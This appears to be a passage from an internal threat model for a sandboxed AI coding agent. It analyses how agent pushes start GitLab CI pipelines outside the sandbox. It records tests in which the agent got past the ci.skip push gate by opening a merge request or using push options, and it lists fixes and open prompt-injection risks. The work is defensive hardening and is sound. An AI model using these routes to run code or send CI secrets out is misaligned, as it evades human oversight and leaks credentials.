- Unknowns: where the filter runs (OpenShell rules cannot rewrite response bodies; it would be a proxy in `zero-cp` or an MCP wrapper); whether labelling changes model behaviour at all; cost of the membership lookups. OpenAPPA covers part of this inside the sandbox (see `../ai-docs/tool-eval-paperclip-openappa.md`, not adopted).
- Cost: another parser of forge responses on the host; does nothing for web pages, dependencies or logs.

## 7. P14 in depth: CI is code execution outside the sandbox

Added 2026-11-16 (#101). From GitLab documentation and reasoning; the test of 2026-11-16 is noted below.

**Why it matters.** Everything else the agent does stays inside the sandbox or passes a zero layer. CI does not: a push to the session branch (allowed by design, L4) starts a pipeline with no human in between, and the pipeline runs whatever the branch contains. No exploit is needed.

**Why the developer trust model does not apply.** GitLab lets every Developer edit the pipeline because a human who sends all CI variables to a remote server is unlikely and accountable. A corrupted agent has neither property: it does it at once, whenever an injected prompt says so. The agent's push must be treated as untrusted input to CI, like a fork MR from a stranger, although it carries the developer's identity (ADR 0034).

**Forbidding edits of `.gitlab-ci.yml` does not close it.** The existing pipeline already runs agent-written tests, Makefiles, scripts and Dockerfiles.

| Reachable from the job | Severity | Note |
|---|---|---|
| CI variables not marked protected (project, group, inherited) | high | masking only hides them in the log |
| Unrestricted egress from the runner | high | bypasses the sandbox allowlist (L1): whole repo can leave |
| OIDC id tokens (cloud, OpenBao) | high where used | if the trust policy has no branch condition |
| Job token | medium | read project, write its package/container registry, projects that allowlist it |
| Code execution on the runner | low on gitlab.com shared runners, high on self-hosted (docker socket, privileged, internal network) | |
| Compute minutes | low | |

Not reachable: protected variables, protected environments, merge.

**Tested 2026-11-16 (#102, gitlab.com, self-hosted group runner):** a push without `ci.skip` ran the agent's job automatically; it read an unprotected CI variable, not a protected one, had `CI_JOB_TOKEN` and open internet. With `ci.skip` the pipeline is recorded as `skipped`; the pipeline API calls are refused for the agent token (REST create/retry/trigger/schedule/MR pipeline, GraphQL). Built: push gate adds `ci.skip` unless capability `ci.run` is approved (ADR 0035); `zero doctor` fails on unprotected project CI variables. Not built: check of inherited group variables and runner scope.

**Tested 2026-11-23 (#126, #134, gitlab.com, default capabilities, no `ci.run`):** the gate does not hold against a merge request. The agent pushed a `.gitlab-ci.yml` with a rule for `merge_request_event` (push pipeline `skipped`), then opened a merge request with its own token (`gitlab.mr.create`). GitLab started a pipeline with source `merge_request_event` and the agent's job ran on the runner. A later push with `ci.skip` while the merge request is open skips both pipelines; only the creation of the merge request starts one. The push option `merge_request.create` did the same with push permission alone. Closed (#134, ADR 0044): `gitlab.mr.create` is not a default capability and needs `ci.run`; the gate refuses the agent's push options. `tests/attacks/forge.sh` checks REST, push option and MCP `save_merge_request`.

**Tested 2026-11-23 (#126, gitlab.com, `ci.run` granted):** the gate pushes the pack to a temporary branch with `ci.skip`, asks GitLab which files the commit changes against the default branch and adds `ci.skip` to the push of the session branch while a pipeline definition file is among them (ADR 0045). A push that added `.gitlab-ci.yml` and a later push of a code file on the same branch were both recorded `skipped`, with `remote: zero: pipeline skipped: ...` in the push output; after the definition change was taken back the gate added no `ci.skip`. No temporary branch stayed behind. Not shown: a pipeline that runs after such a push, because the test project has no `.gitlab-ci.yml` on its default branch.

**Candidate layers (status before #102).**

| Layer | Closes | Status |
|---|---|---|
| GitLab: variables protected, runners only for protected branches | secrets, self-hosted runner | GitLab feature; `zero doctor` check not built |
| No automatic pipeline for agent pushes: gate adds `ci.skip`, human starts the pipeline from the MR after reading the diff | everything, as long as the human reads | untested; agent may be able to start a pipeline through the API |
| Pipeline config from another project | edits of the pipeline file only | untested on gitlab.com Free; scripts still run |
| Separate untrusted runner for `zero/*` branches (no secrets, egress allowlist) | secrets, egress | idea; needs runner admin |

## 8. Open, not tested yet

Prompt injection via tool output (A07, F04), social-engineered rule approval (X06, F04), VS Code server phoning home (X08, F05), VM driver (C13, F09).
